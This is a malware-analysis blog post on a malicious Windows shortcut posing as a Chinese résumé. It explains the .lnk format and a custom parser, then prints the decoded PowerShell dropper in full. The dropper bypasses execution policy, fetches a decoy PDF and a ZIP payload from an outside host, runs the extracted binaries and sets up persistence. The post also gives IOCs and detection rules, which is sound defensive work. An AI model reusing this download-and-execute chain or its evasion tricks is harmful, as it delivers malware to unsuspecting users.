---
title: "Anatomy of a Malicious Windows Shortcut (.lnk)"
image: "/images/blog/mal/lnk/lnk-malware.png"
date: "2026-12-25"
excerpt: "A Windows Shell Link (.lnk) is a binary pointer-plus-metadata structure that tells the system where to find a target file, how to launch it, and carries a snapshot of its attributes. This writeup dissects a malicious .lnk sample that abuses that design to launch hidden PowerShell, download two remote payloads, and establish persistence all while masquerading as a Chinese-language résumé PDF."
category: "Malware Analysis"
---

![phishing using .lnk file illustration](/images/blog/mal/lnk/mal-file-type.png)

A Windows shortcut/Shell Link (`.lnk`) file is a binary file structure that does not contain the target program itself, it stores the reference information and metadata needed to locate and launch it. Windows Shell parses the .lnk binary to extract the target path and arguments, then calls CreateProcessW to launch the intended executable with those parameters. 

This writeup dissects a malicious `.lnk` sample that abuses that design to **launch hidden PowerShell, download two remote payloads, and establish persistence** — all while masquerading as a Chinese-language resume PDF.

The sample is a **disguised downloader/dropper**:

- **Lure**: `Name = 我的简历` ("My Resume"), displayed with the **Microsoft Edge icon**.
- **Execution**: `powershell.exe -NoP -ep Bypass -w h` running an inline script.
- **Payloads**: a decoy PDF and a ZIP archive fetched from `pan.tenire.com`.
- **Persistence**: `keytool.exe` (renamed binary) and `CreateHiddenTask.vbs` dropped into `%APPDATA%\Security`.


## What is inside a normal `.lnk` file

A `.lnk` is a **pointer + metadata** binary. It tells the system **where to find the target**, **how to launch it**, and carries **a snapshot of the target file's attributes**. Its on-disk layout is defined by Microsoft's `[MS-SHLLINK]` specification.

### ShellLinkHeader

A fixed header at offset `0x00` records the basic properties of the shortcut and its target:

| Field | Meaning |
|---|---|
| `HeaderSize` | Size of the header (must be `0x0000004C`) |
| `LinkCLSID` | Class identifier for Shell Link (`01140200-0000-0000-C000-000000000046`) |
| `LinkFlags` | Bitmask describing which optional structures follow |
| `FileAttributes` | Target file attributes (read-only, hidden, system, …) |
| `CreationTime` / `AccessTime` / `WriteTime` | Target `FILETIME` timestamps |
| `FileSize` | Target file size |
| `IconIndex` | Icon resource index |
| `ShowCommand` | Window state on launch |
| `Hotkey` | Keyboard shortcut used to launch the shortcut |

### Target location information

The core of the shortcut — used to find the target:

- **`LinkTargetIDList`** — a structured list describing the target's path in the Shell namespace (e.g. *My Computer → C: → Windows → System32 → powershell.exe*).
- **`LinkInfo`** — the local absolute path or network path, drive type, serial number, and volume label.
- **`RelativePath`** — the path of the target relative to the shortcut file.

### StringData

Optional text used for display or execution:

- **`Name`** — descriptive text shown to the user.
- **`WorkingDir`** — working directory when the target is launched.
- **`Arguments`** — command-line parameters passed to the target.
- **`IconLocation`** — path to the icon file.

### ExtraData blocks

A series of optional blocks identified by signatures, storing extended information:

- **Environment variable block** — paths containing environment variables.
- **Tracker block** — machine name where the shortcut was created, volume GUID, file object GUID; used to track file identity across moves and renames.
- **Property store block** — an extensible set of properties for applications to store custom data.

---

## How to write a `.lnk` parser

I wrote a standalone C parser (`lnk_dump`) that walks the file strictly according to `[MS-SHLLINK]`, without relying on Windows COM interfaces, so it can run on any platform and be scripted into triage pipelines.

The parser is driven by the `LinkFlags` bitmask and proceeds in the specification's fixed order: header → `LinkTargetIDList` → `LinkInfo` → `StringData` → `ExtraData`.

**Header.** Read the 76-byte `ShellLinkHeader`, validate `HeaderSize` and `LinkCLSID`, decode every flag bit and every `FileAttributes` bit, and convert the three `FILETIME` values to readable UTC timestamps.

**`LinkTargetIDList`.** Read the `IDListSize`, then walk each `ItemID` (size-prefixed) until the terminal `0x0000` entry, dumping each item as hex + ASCII.

**`LinkInfo`.** Read the block, its flags, the offsets of `VolumeID`, `LocalBasePath`, `CommonNetworkRelativeLink`, and `CommonPathSuffix`, then resolve each offset to print the corresponding strings and volume metadata.

**`StringData`.** Conditionally parse `Name`, `RelativePath`, `WorkingDir`, `Arguments`, and `IconLocation` based on the flags. Each is a length-prefixed string, encoded in **UTF-16LE when `IsUnicode` is set**, otherwise ANSI.

**`ExtraData`.** Walk trailing blocks by signature and size, printing each block type and parsing the interesting ones (`EnvironmentVariableDataBlock`, `TrackerDataBlock`).

Two implementation details mattered in practice:

**UTF-16LE decoding.** The `IsUnicode` flag (bit 7 of `LinkFlags`) tells the parser how to interpret the `StringData` strings. The parser decodes UTF-16LE (including surrogate pairs) and writes UTF-8 to stdout. If the terminal is not UTF-8, the Chinese characters appear as mojibake — a display issue, not a parser bug. Running under a UTF-8 console (`chcp 65001` on Windows, or Windows Terminal) renders them correctly.

**Length-prefix arithmetic.** `StringData` entries store a **character** count, not a byte count. The parser multiplies by 2 when `IsUnicode` is set. Getting this wrong shifts every subsequent string, so it is the first thing to validate.

[read more on the parser here](https://0xi6r.github.io/#/blog?post=lnk-parser)


## Triage: running the parser on the sample

```
lnk_dump.exe mal.bin > out.txt
```
```
lnk_dump.exe mal.bin
```

![screenshot: lnk-dump.png — the full parser output](/images/blog/mal/lnk/lnk-dump.png)

Reading the output, it's clear this is a **malicious `.lnk` that uses PowerShell to download and execute a second-stage payload**.

## Analysis of the output

### Disguise/social engineering

| Field | Value | Purpose |
|---|---|---|
| `Name` | `我的简历` ("My Resume") | Lure filename in Chinese |
| `IconLocation` | `%ProgramFiles(x86)%\Microsoft\Edge\Application\msedge.exe` | Displays the **Microsoft Edge icon** |
| `IconIndex` | `11` | Specific icon resource from `msedge.exe` |
| `ShowCommand` | `7` (`SW_SHOWMINNOACTIVE`, non-standard) | Minimal/no UI on launch |

The file pretends to be a résumé/document associated with a browser, but it is a shortcut that runs PowerShell. This is **icon spoofing**: the victim sees an Edge-icon document, not a script.


![screenshot: highlighted ShellLinkHeader + NAME_STRING + ICON_LOCATION sections](/images/blog/mal/lnk/link-dump1.png)

### Execution chain

**Target** (from `RelativePath` and the `IDList`):

```
..\..\..\..\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe
```

**Arguments:**

```
-NoP -ep Bypass -w h <inline PowerShell script>
```

- `-NoP` = `-NoProfile` — skip profile scripts.
- `-ep Bypass` = `-ExecutionPolicy Bypass` — ignore execution policy.
- `-w h` = `-WindowStyle Hidden` — no visible console.

The shortcut therefore silently launches PowerShell with the execution policy disabled and runs an inline script — no dropped `.ps1`, no visible window.

![screenshot: highlighted `IDList` item 6 and the `Arguments` string](/images/blog/mal/lnk/lnk-dump3.png)

### Decoding the PowerShell payload

```powershell
$localPath = (Get-Location).Path

# 1. Self-delete the shortcut
Remove-Item -Path "$localPath\我的简历.lnk" -Force

# 2. Download a decoy PDF and open it
$h='ht'; $t='tps'
curl "https://pan.tenire.com/down.php/c5932995bbb5708687fb1014ee01d6b9.pdf" `
     -o "$localPath\我的简历.pdf"
Start-Process -FilePath "$localPath\我的简历.pdf"

# 3. Create a hidden staging directory
if (-not (Test-Path "$env:APPDATA\Security")) {
    New-Item -Type Directory "$env:APPDATA\Security" -Force | Out-Null
}

# 4. Download and extract a ZIP payload
curl "https://pan.tenire.com/down.php/83b341a1caab40ad1e7adb9fb4a8b911.zip" `
     -o "$env:APPDATA\Security\pkg.zip"
Expand-Archive -Path "$env:APPDATA\Security\pkg.zip" `
               -DestinationPath "$env:APPDATA\Security" -Force
Remove-Item "$env:APPDATA\Security\pkg.zip" -Force

# 5. Execute the extracted payload
& "$env:APPDATA\Security\keytool.exe"
& "$env:APPDATA\Security\CreateHiddenTask.vbs"
```

**Self-delete** — `Remove-Item ... .lnk -Force`. Anti-forensics: the shortcut disappears after first run.

**Decoy PDF** — downloads `我的简历.pdf` from `pan.tenire.com` and opens it with `Start-Process`. The victim sees a résumé PDF, which distracts from the background activity.

**Staging directory** — creates `%APPDATA%\Security` (a legitimate-sounding name, hidden from casual browsing).

**ZIP payload** — downloads and extracts `pkg.zip` into `%APPDATA%\Security`, then deletes the ZIP.

**Execution** — runs `keytool.exe` and `CreateHiddenTask.vbs` from the staging folder.

- `keytool.exe` is almost certainly a **renamed malware binary** (the real `keytool.exe` is a Java tool, but here it sits in `%APPDATA%`, so the name is pure masquerading).
- `CreateHiddenTask.vbs` is a VBScript whose name says it all: **create a hidden scheduled task** for persistence.

![screenshot: annotated Arguments line with stage markers](/images/blog/mal/lnk/lnk-dump4.png)

## Indicators of compromise

**Network**

- `hxxps://pan.tenire.com/down.php/c5932995bbb5708687fb1014ee01d6b9.pdf`
- `hxxps://pan.tenire.com/down.php/83b341a1caab40ad1e7adb9fb4a8b911.zip`
- Domain: `pan.tenire.com`

**Filesystem**

- `%APPDATA%\Security\` — staging directory
- `%APPDATA%\Security\pkg.zip` — downloaded archive (deleted after extraction)
- `%APPDATA%\Security\keytool.exe` — dropped payload
- `%APPDATA%\Security\CreateHiddenTask.vbs` — persistence script
- `<cwd>\我的简历.pdf` — decoy PDF
- `<cwd>\我的简历.lnk` — the shortcut (self-deleted)

**Command line**

- `powershell.exe -NoP -ep Bypass -w h ...`
- `curl` to `pan.tenire.com`
- `Expand-Archive`, `New-Item -Type Directory`, `Start-Process`

**Persistence**

- A hidden scheduled task created by `CreateHiddenTask.vbs` (the exact task name requires the VBS to confirm).


## Additional observations

- **`LinkFlags = 0xED`** = `HasLinkTargetIDList | HasName | HasRelativePath | HasArguments | HasIconLocation | IsUnicode`. Notably **no `HasWorkingDir`** — the payload relies on `(Get-Location).Path`, so it operates in whatever directory the `.lnk` was opened from.
- **`IDList` item 6** contains `powershell.exe` (`70 6F 77 65 72 73 68 65 6C 6C 2E 65 78 65`), matching the `RelativePath`.
- **All-zero timestamps, `FileSize`, `FileAttributes`** — the header carries no target metadata, typical of shortcuts generated programmatically by a builder script rather than by the Windows Shell.
- **`$h='ht'; $t='tps'`** — string splitting to avoid naive `http`/`https` detection in static scanners.
- **`ExtraData` blocks** (`SpecialFolderDataBlock`, `KnownFolderDataBlock`, `PropertyStoreDataBlock`) are ordinary Windows-generated metadata and do not change the verdict.

## Conlusion

**Malicious — downloader/dropper via disguised shortcut.** The file:

- Masquerades as a resume PDF with the Edge icon,
- Launches hidden PowerShell with execution-policy bypass,
- Self-deletes,
- Downloads a decoy PDF and a ZIP payload from `pan.tenire.com`,
- Drops `keytool.exe` and `CreateHiddenTask.vbs` into `%APPDATA%\Security`,
- Establishes persistence via a hidden scheduled task.

## Detection

- **`.lnk` files whose `Arguments` contain `-ep Bypass`, `-w h`, `-NoP`, or `curl`/`Start-Process`** — high-signal for this family. Hash-based detection on the `.lnk` itself is brittle; behavior- and argument-based rules survive builder variation.
- **`IconLocation` pointing at a browser binary while `Name`/`Arguments` reference PowerShell** — strong icon-spoofing signal.
- **PowerShell spawning `curl.exe` and `Expand-Archive`** in the same command line — the download-and-extract pattern.
- **Process creation from `%APPDATA%\<benign-looking name>\keytool.exe`** — legitimate `keytool.exe` lives in a Java installation, not under `%APPDATA%`.
- **Scheduled task creation from `wscript.exe`/`cscript.exe` running a `.vbs`** — persistence.
